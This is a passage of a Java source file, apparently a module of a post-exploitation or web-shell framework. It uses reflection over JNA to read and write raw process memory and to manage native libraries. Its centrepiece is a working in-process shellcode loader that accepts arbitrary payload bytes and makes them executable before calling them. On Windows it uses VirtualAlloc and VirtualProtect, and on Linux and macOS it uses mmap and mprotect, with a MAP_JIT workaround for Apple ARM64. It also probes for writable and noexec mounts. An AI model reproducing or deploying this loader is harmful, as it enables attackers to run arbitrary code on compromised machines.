        int len = parseInt(argString(args, "length", String.valueOf(Math.min(maxLen[0], 256L))), 64);
        if (len < 0) len = 0;
        if (len > MAX_MEMORY_READ_BYTES) len = MAX_MEMORY_READ_BYTES;
        byte[] buf = (byte[]) clsPointer.getMethod("getByteArray", new Class[]{Long.TYPE, Integer.TYPE})
                .invoke(ptr, new Object[]{new Long(offset), new Integer(len)});
        out.put("ok", "1");
        out.put("length", String.valueOf(buf.length));
        out.put("hex", hexEncode(buf));
        out.put("data", buf);
    }

    private void handleWriteMemory(Map args, Map out) throws Exception {
        Object ptr = resolvePointer(args, out, null);
        if (ptr == null) return;
        long offset = parseLong(argString(args, "offset", "0"), 0L);
        byte[] data = args.get("data") instanceof byte[] ? (byte[]) args.get("data") : decodeBytesFlexible(argString(args, "hex", argString(args, "data_b64", "")));
        if (data == null || data.length == 0) {
            setErr(out, "invalid_argument", "data bytes or hex payload required");
            return;
        }
        clsPointer.getMethod("write", new Class[]{Long.TYPE, byte[].class, Integer.TYPE, Integer.TYPE})
                .invoke(ptr, new Object[]{new Long(offset), data, new Integer(0), new Integer(data.length)});
        out.put("ok", "1");
        out.put("written", String.valueOf(data.length));
    }

    private void handleReadString(Map args, Map out) throws Exception {
        Object ptr = resolvePointer(args, out, null);
        if (ptr == null) return;
        long offset = parseLong(argString(args, "offset", "0"), 0L);
        boolean wide = isTrue(argString(args, "wide", "0"));
        Object res;
        if (wide) {
            res = clsPointer.getMethod("getWideString", new Class[]{Long.TYPE}).invoke(ptr, new Object[]{new Long(offset)});
        } else {
            res = clsPointer.getMethod("getString", new Class[]{Long.TYPE, String.class}).invoke(ptr, new Object[]{new Long(offset), "UTF-8"});
        }
        out.put("ok", "1");
        out.put("value", res == null ? "" : String.valueOf(res));
    }

    private void handleWriteString(Map args, Map out) throws Exception {
        Object ptr = resolvePointer(args, out, null);
        if (ptr == null) return;
        long offset = parseLong(argString(args, "offset", "0"), 0L);
        boolean wide = isTrue(argString(args, "wide", "0"));
        String val = argString(args, "value", "");
        if (wide) {
            clsPointer.getMethod("setWideString", new Class[]{Long.TYPE, String.class}).invoke(ptr, new Object[]{new Long(offset), val});
        } else {
            clsPointer.getMethod("setString", new Class[]{Long.TYPE, String.class, String.class}).invoke(ptr, new Object[]{new Long(offset), val, "UTF-8"});
        }
        out.put("ok", "1");
        out.put("value", val);
    }

    private void handleFree(Map args, Map out) {
        String id = argString(args, "mem_id", "").trim();
        if (id.length() == 0) id = argString(args, "str_id", "").trim();
        if (id.length() == 0) id = argString(args, "handle_id", "").trim();
        Object[] rec;
        synchronized (this) {
            rec = (Object[]) mems.remove(id);
            if (rec != null) {
                totalAllocated -= ((Long) rec[1]).longValue();
                if (totalAllocated < 0L) totalAllocated = 0L;
            }
        }
        if (rec == null) {
            setErr(out, "handle_not_found", "memory handle not found: " + id);
            return;
        }
        try { rec[0].getClass().getMethod("close", new Class[0]).invoke(rec[0], new Object[0]); } catch (Throwable ignored) {}
        out.put("ok", "1");
        out.put("freed", id);
    }

    private void handleReleaseLibrary(Map args, Map out) {
        String libId = argString(args, "lib_id", "").trim();
        Object nl;
        synchronized (this) {
            nl = libs.remove(libId);
            libNames.remove(libId);
            if (nl != null) {
                for (Iterator it = funcs.entrySet().iterator(); it.hasNext();) {
                    Map.Entry e = (Map.Entry) it.next();
                    if (libId.equals(String.valueOf(((Object[]) e.getValue())[1]))) {
                        it.remove();
                    }
                }
            }
        }
        if (nl == null) {
            setErr(out, "handle_not_found", "library handle not found: " + libId);
            return;
        }
        try { nl.getClass().getMethod("dispose", new Class[0]).invoke(nl, new Object[0]); } catch (Throwable ignored) {}
        out.put("ok", "1");
        out.put("released", libId);
    }

    private void handleListHandles(Map out) {
        List libList = new ArrayList();
        List fnList = new ArrayList();
        List memList = new ArrayList();
        synchronized (this) {
            for (Iterator it = libNames.entrySet().iterator(); it.hasNext();) {
                Map.Entry e = (Map.Entry) it.next();
                Map m = new LinkedHashMap();
                m.put("lib_id", String.valueOf(e.getKey()));
                m.put("path", String.valueOf(e.getValue()));
                libList.add(m);
            }
            for (Iterator it = funcs.entrySet().iterator(); it.hasNext();) {
                Map.Entry e = (Map.Entry) it.next();
                Object[] r = (Object[]) e.getValue();
                Map m = new LinkedHashMap();
                m.put("fn_id", String.valueOf(e.getKey()));
                m.put("lib_id", String.valueOf(r[1]));
                m.put("symbol", String.valueOf(r[2]));
                fnList.add(m);
            }
            for (Iterator it = mems.entrySet().iterator(); it.hasNext();) {
                Map.Entry e = (Map.Entry) it.next();
                Object[] r = (Object[]) e.getValue();
                Map m = new LinkedHashMap();
                m.put("handle_id", String.valueOf(e.getKey()));
                m.put("kind", String.valueOf(r[2]));
                m.put("size", String.valueOf(r[1]));
                try { m.put("address", "0x" + Long.toHexString(pointerNativeValue(r[0]))); } catch (Throwable ignored) {}
                memList.add(m);
            }
        }
        out.put("ok", "1");
        out.put("libraries", libList);
        out.put("functions", fnList);
        out.put("memory", memList);
        out.put("total_allocated_bytes", String.valueOf(totalAllocated));
    }

    // ==================== Phase 4b optional in-process shellcode ====================

    private void handleInProcessShellcode(Map args, Map out) throws Exception {
        byte[] payload = args.get("payload") instanceof byte[] ? (byte[]) args.get("payload") : null;
        if (payload == null || payload.length == 0) {
            setErr(out, "invalid_argument", "shellcode payload bytes required");
            return;
        }
        int entryOffset = parseInt(argString(args, "entry_offset", "0"), 0);
        if (entryOffset < 0 || entryOffset >= payload.length) {
            setErr(out, "invalid_argument", "entry_offset out of bounds");
            return;
        }
        String normOs = normalizeOs(System.getProperty("os.name", ""));
        Method getInst = clsNativeLibrary.getMethod("getInstance", new Class[]{String.class});
        Method getFunc = clsNativeLibrary.getMethod("getFunction", new Class[]{String.class});
        Method invokeLong = clsFunction.getMethod("invokeLong", new Class[]{Object[].class});
        Method invokeInt = clsFunction.getMethod("invokeInt", new Class[]{Object[].class});
        Method invokeVoid = clsFunction.getMethod("invokeVoid", new Class[]{Object[].class});
        Method invokePtr = clsFunction.getMethod("invokePointer", new Class[]{Object[].class});
        Method getFnPtr = clsFunction.getMethod("getFunction", new Class[]{clsPointer});
        Method writeM = clsPointer.getMethod("write", new Class[]{Long.TYPE, byte[].class, Integer.TYPE, Integer.TYPE});
        Method shareM = clsPointer.getMethod("share", new Class[]{Long.TYPE});

        if ("windows".equals(normOs)) {
            Object k32 = getInst.invoke(null, new Object[]{"kernel32"});
            Object vAlloc = getFunc.invoke(k32, new Object[]{"VirtualAlloc"});
            Object vProt = getFunc.invoke(k32, new Object[]{"VirtualProtect"});
            Object vFree = getFunc.invoke(k32, new Object[]{"VirtualFree"});
            Object fCache = getFunc.invoke(k32, new Object[]{"FlushInstructionCache"});
            Object curProc = getFunc.invoke(k32, new Object[]{"GetCurrentProcess"});
            Object mem = invokePtr.invoke(vAlloc, new Object[]{new Object[]{null, new Long(payload.length), new Integer(0x3000), new Integer(0x04)}});
            if (mem == null || pointerNativeValue(mem) == 0L) {
                setErr(out, "mem_protect_failed", "VirtualAlloc RW failed");
                return;
            }
            try {
                writeM.invoke(mem, new Object[]{new Long(0L), payload, new Integer(0), new Integer(payload.length)});
                Object procH = invokePtr.invoke(curProc, new Object[]{new Object[0]});
                invokeInt.invoke(fCache, new Object[]{new Object[]{procH, mem, new Long(payload.length)}});
                Object oldProt = clsMemory.getConstructor(new Class[]{Long.TYPE}).newInstance(new Object[]{new Long(4L)});
                invokeInt.invoke(vProt, new Object[]{new Object[]{mem, new Long(payload.length), new Integer(0x20), oldProt}});
                Object entryPtr = shareM.invoke(mem, new Object[]{new Long(entryOffset)});
                Object scFn = getFnPtr.invoke(null, new Object[]{entryPtr});
                long rc = ((Long) invokeLong.invoke(scFn, new Object[]{new Object[]{null, new Long(0L)}})).longValue();
                out.put("ok", "1");
                out.put("execution_mode", "in_process");
                out.put("exit_code", String.valueOf((int) (rc & 0xFFL)));
                out.put("return_value", String.valueOf(rc));
            } finally {
                invokeInt.invoke(vFree, new Object[]{new Object[]{mem, new Long(0L), new Integer(0x8000)}});
            }
            return;
        }

        // POSIX (Linux / macOS)
        Object libc = getInst.invoke(null, new Object[]{"c"});
        Object mmapFn = getFunc.invoke(libc, new Object[]{"mmap"});
        Object mprotFn = getFunc.invoke(libc, new Object[]{"mprotect"});
        Object munmapFn = getFunc.invoke(libc, new Object[]{"munmap"});
        long pageSize = 16384L;
        long allocLen = ((payload.length + pageSize - 1L) / pageSize) * pageSize;
        boolean isMac = "darwin".equals(normOs);
        String osArch = System.getProperty("os.arch", "").toLowerCase();
        boolean macArm64 = isMac && ("aarch64".equals(osArch) || "arm64".equals(osArch));
        int mapFlags = isMac ? 0x1002 : 0x22;
        Object mem = null;
        long addr = -1L;
        boolean usedJit = false;
        boolean writtenAndProtected = false;

        if (macArm64) {
            mem = invokePtr.invoke(mmapFn, new Object[]{new Object[]{null, new Long(allocLen), new Integer(3), new Integer(mapFlags), new Integer(-1), new Long(0L)}});
            addr = mem == null ? -1L : pointerNativeValue(mem);
            boolean mapped = !(addr == -1L || addr == 0L);
            boolean rxOk = false;
            if (mapped) {
                try {
                    writeM.invoke(mem, new Object[]{new Long(0L), payload, new Integer(0), new Integer(payload.length)});
                    try {
                        Object ic = getFunc.invoke(libc, new Object[]{"sys_icache_invalidate"});
                        invokeVoid.invoke(ic, new Object[]{new Object[]{mem, new Long(payload.length)}});
                    } catch (Throwable ignored) {}
                    int prc = ((Integer) invokeInt.invoke(mprotFn, new Object[]{new Object[]{mem, new Long(allocLen), new Integer(5)}})).intValue();
                    rxOk = (prc == 0);
                } catch (Throwable ignored) {
                    rxOk = false;
                }
            }
            if (rxOk) {
                writtenAndProtected = true;
            } else {
                if (mapped) {
                    try { invokeInt.invoke(munmapFn, new Object[]{new Object[]{mem, new Long(allocLen)}}); } catch (Throwable ignored) {}
                }
                mem = invokePtr.invoke(mmapFn, new Object[]{new Object[]{null, new Long(allocLen), new Integer(7), new Integer(0x1802), new Integer(-1), new Long(0L)}});
                addr = mem == null ? -1L : pointerNativeValue(mem);
                if (addr == -1L || addr == 0L) {
                    setErr(out, "mem_protect_failed", "mmap/mprotect RX and MAP_JIT fallback failed");
                    return;
                }
                usedJit = true;
            }
        } else {
            mem = invokePtr.invoke(mmapFn, new Object[]{new Object[]{null, new Long(allocLen), new Integer(3), new Integer(mapFlags), new Integer(-1), new Long(0L)}});
            addr = mem == null ? -1L : pointerNativeValue(mem);
            if (addr == -1L || addr == 0L) {
                setErr(out, "mem_protect_failed", "mmap RW failed");
                return;
            }
        }
        try {
            if (usedJit) {
                Object jitProtectFn = null;
                try { jitProtectFn = getFunc.invoke(libc, new Object[]{"pthread_jit_write_protect_np"}); } catch (Throwable ignored) {}
                try {
                    if (jitProtectFn != null) {
                        try { invokeVoid.invoke(jitProtectFn, new Object[]{new Object[]{new Integer(0)}}); } catch (Throwable ignored) {}
                    }
                    writeM.invoke(mem, new Object[]{new Long(0L), payload, new Integer(0), new Integer(payload.length)});
                    try {
                        Object ic = getFunc.invoke(libc, new Object[]{"sys_icache_invalidate"});
                        invokeVoid.invoke(ic, new Object[]{new Object[]{mem, new Long(payload.length)}});
                    } catch (Throwable ignored) {}
                    if (jitProtectFn != null) {
                        try { invokeVoid.invoke(jitProtectFn, new Object[]{new Object[]{new Integer(1)}}); } catch (Throwable ignored) {}
                    }
                } catch (Throwable t) {
                    setErr(out, "mem_protect_failed", "MAP_JIT shellcode write failed: " + String.valueOf(t.getMessage()));
                    return;
                }
            } else if (!writtenAndProtected) {
                try {
                    writeM.invoke(mem, new Object[]{new Long(0L), payload, new Integer(0), new Integer(payload.length)});
                    if (isMac) {
                        try {
                            Object ic = getFunc.invoke(libc, new Object[]{"sys_icache_invalidate"});
                            invokeVoid.invoke(ic, new Object[]{new Object[]{mem, new Long(payload.length)}});
                        } catch (Throwable ignored) {}
                    }
                    int prc = ((Integer) invokeInt.invoke(mprotFn, new Object[]{new Object[]{mem, new Long(allocLen), new Integer(5)}})).intValue();
                    if (prc != 0) {
                        setErr(out, "mem_protect_failed", "mprotect RX failed rc=" + prc);
                        return;
                    }
                } catch (Throwable t) {
                    setErr(out, "mem_protect_failed", "shellcode memory write failed: " + String.valueOf(t.getMessage()));
                    return;
                }
            }
            Object entryPtr = shareM.invoke(mem, new Object[]{new Long(entryOffset)});
            Object scFn = getFnPtr.invoke(null, new Object[]{entryPtr});
            long rc = ((Long) invokeLong.invoke(scFn, new Object[]{new Object[]{null, new Long(0L)}})).longValue();
            out.put("ok", "1");
            out.put("execution_mode", "in_process");
            out.put("exit_code", String.valueOf((int) (rc & 0x7FL)));
            out.put("return_value", String.valueOf(rc));
        } finally {
            try { invokeInt.invoke(munmapFn, new Object[]{new Object[]{mem, new Long(allocLen)}}); } catch (Throwable ignored) {}
        }
    }

    // ==================== Utilities ====================

    private long pointerNativeValue(Object ptr) throws Exception {
        Method m = clsPointer.getMethod("nativeValue", new Class[]{clsPointer});
        return ((Long) m.invoke(null, new Object[]{ptr})).longValue();
    }

    private static String normalizeOs(String raw) {
        String s = raw == null ? "" : raw.trim().toLowerCase();
        if (s.indexOf("mac") >= 0 || s.indexOf("darwin") >= 0 || s.indexOf("os x") >= 0) return "darwin";
        if (s.indexOf("win") >= 0) return "windows";
        if (s.indexOf("linux") >= 0) return "linux";
        return s;
    }

    private static void restoreProp(String key, String prev) {
        try {
            if (prev == null) System.clearProperty(key);
            else System.setProperty(key, prev);
        } catch (Throwable ignored) {}
    }

    private static boolean probeWritable(File dir) {
        File p = null;
        try {
            p = File.createTempFile("noone-jna-probe-", ".tmp", dir);
            FileOutputStream fos = new FileOutputStream(p);
            fos.write(1);
            fos.close();
            return true;
        } catch (Throwable t) {
            return false;
        } finally {
            if (p != null) p.delete();
        }
    }

    private static boolean isLinuxNoExec(File dir) {
        if (dir == null) return false;
        String os = System.getProperty("os.name", "").toLowerCase();
        if (os.indexOf("linux") < 0) return false;
        String target;
        try { target = dir.getCanonicalPath(); } catch (Throwable t) { target = dir.getAbsolutePath(); }
        File f = new File("/proc/self/mountinfo");
        boolean mi = true;
        if (!f.isFile() || !f.canRead()) { f = new File("/proc/mounts"); mi = false; }
        if (!f.isFile() || !f.canRead()) return false;
        BufferedReader br = null;
        int bestLen = -1;
        boolean bestNoExec = false;
        try {
            br = new BufferedReader(new InputStreamReader(new FileInputStream(f), "UTF-8"));
            String line;
            while ((line = br.readLine()) != null) {
                String mp = null;
                String opts = null;
                if (mi) {
                    String[] parts = line.split(" ");
                    if (parts.length >= 6) {
                        mp = unescapeMountPath(parts[4]);
                        opts = parts[5];
                        int sep = line.indexOf(" - ");
                        if (sep > 0) {
                            String[] after = line.substring(sep + 3).split(" ");
                            if (after.length >= 3) opts = opts + "," + after[2];
                        }
                    }
                } else {
                    String[] parts = line.split(" ");
                    if (parts.length >= 4) {
                        mp = unescapeMountPath(parts[1]);
                        opts = parts[3];
                    }
                }
                if (mp == null || opts == null) continue;
                boolean match = "/".equals(mp) ? target.startsWith("/") : (target.equals(mp) || target.startsWith(mp + "/"));
                if (match && mp.length() > bestLen) {
                    bestLen = mp.length();
                    bestNoExec = hasNoExecOption(opts);
                }
            }
        } catch (Throwable ignored) {
        } finally {
            if (br != null) { try { br.close(); } catch (Throwable ignored) {} }
        }
        return bestNoExec;
    }

    private static boolean hasNoExecOption(String opts) {
        if (opts == null) return false;
        String[] tokens = opts.split(",");
        for (int i = 0; i < tokens.length; i++) {
            if ("noexec".equals(tokens[i].trim())) return true;
        }
        return false;
    }

    private static String unescapeMountPath(String raw) {
        if (raw == null) return "";
        if (raw.indexOf('\\') < 0) return raw;
        StringBuffer sb = new StringBuffer();
        for (int i = 0; i < raw.length(); i++) {
            char c = raw.charAt(i);
            if (c == '\\' && i + 3 < raw.length()) {
                try {
                    sb.append((char) Integer.parseInt(raw.substring(i + 1, i + 4), 8));
                    i += 3;
                    continue;
                } catch (Throwable ignored) {}
            }
            sb.append(c);
        }
        return sb.toString();
    }

    private static void deleteRecursive(File f) {
        if (f == null || !f.exists()) return;
        if (f.isDirectory()) {
            File[] kids = f.listFiles();
            if (kids != null) {
                for (int i = 0; i < kids.length; i++) deleteRecursive(kids[i]);
            }
        }
        if (!f.delete()) {
            try { f.deleteOnExit(); } catch (Throwable ignored) {}
        }
    }

    private static byte[] readAllBytes(java.io.InputStream is) throws Exception {
        ByteArrayOutputStream out = new ByteArrayOutputStream(4096);
        byte[] buf = new byte[4096];
        int n;
        while ((n = is.read(buf)) >= 0) out.write(buf, 0, n);
        return out.toByteArray();
    }

    private static byte[] decodeBytesFlexible(String raw) {
        String s = raw == null ? "" : raw.trim();
        if (s.length() == 0) return new byte[0];
        String noPrefix = s.startsWith("0x") || s.startsWith("0X") ? s.substring(2) : s;
        String compact = noPrefix.replaceAll("\\s+", "");
        if (compact.length() % 2 == 0 && compact.matches("[0-9a-fA-F]+")) {
            byte[] b = new byte[compact.length() / 2];
            for (int i = 0; i < b.length; i++) {
                b[i] = (byte) Integer.parseInt(compact.substring(i * 2, i * 2 + 2), 16);
            }
            return b;
        }
        String alpha = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        ByteArrayOutputStream out = new ByteArrayOutputStream((compact.length() * 3) / 4);
        int buf = 0, bits = 0;
        for (int i = 0; i < compact.length(); i++) {
            char c = compact.charAt(i);
            if (c == '=') break;
            int idx = alpha.indexOf(c);
            if (idx < 0) continue;
            buf = (buf << 6) | idx;
            bits += 6;
            if (bits >= 8) { bits -= 8; out.write((buf >>> bits) & 0xff); }
        }
        return out.toByteArray();
    }

    private static byte[] utf8Bytes(String s) {
        try { return s.getBytes("UTF-8"); } catch (Throwable t) { return s.getBytes(); }
    }

    private static String randomHex(int n) {
        byte[] b = new byte[n];
        new SecureRandom().nextBytes(b);
        return hexEncode(b);
    }

    private static String hexEncode(byte[] b) {
        StringBuffer sb = new StringBuffer(b.length * 2);
        for (int i = 0; i < b.length; i++) {
            int v = b[i] & 0xff;
            sb.append(HEX.charAt(v >>> 4));
            sb.append(HEX.charAt(v & 0x0f));
        }
        return sb.toString();
    }

    private static int parseTargetMajor(String v) {
        int dot = v.indexOf('.');
        return parseInt(dot > 0 ? v.substring(0, dot) : v, 52);
    }

    private static boolean isTrue(String s) {
        return "1".equals(s) || "true".equalsIgnoreCase(s);
    }

    private static int parseInt(String s, int def) {
        try { return Integer.parseInt(s.trim()); } catch (Throwable t) { return def; }
    }

    private static long parseLong(String s, long def) {
        try {
            String t = s.trim();
            if (t.startsWith("0x") || t.startsWith("0X")) return Long.parseLong(t.substring(2), 16);
            return Long.parseLong(t);
        } catch (Throwable ex) {
            return def;
        }
    }

    private static String argString(Map args, String key, String def) {
        Object v = args.get(key);
        if (v == null) return def;
        if (v instanceof byte[]) {
            try { return new String((byte[]) v, "UTF-8"); } catch (Throwable t) { return new String((byte[]) v); }
        }
        return String.valueOf(v);
    }

    private static void setErr(Map out, String code, String msg) {
        out.put("ok", "0");
        out.put("error_code", code);
        out.put("error_message", msg == null ? code : msg);
    }
}
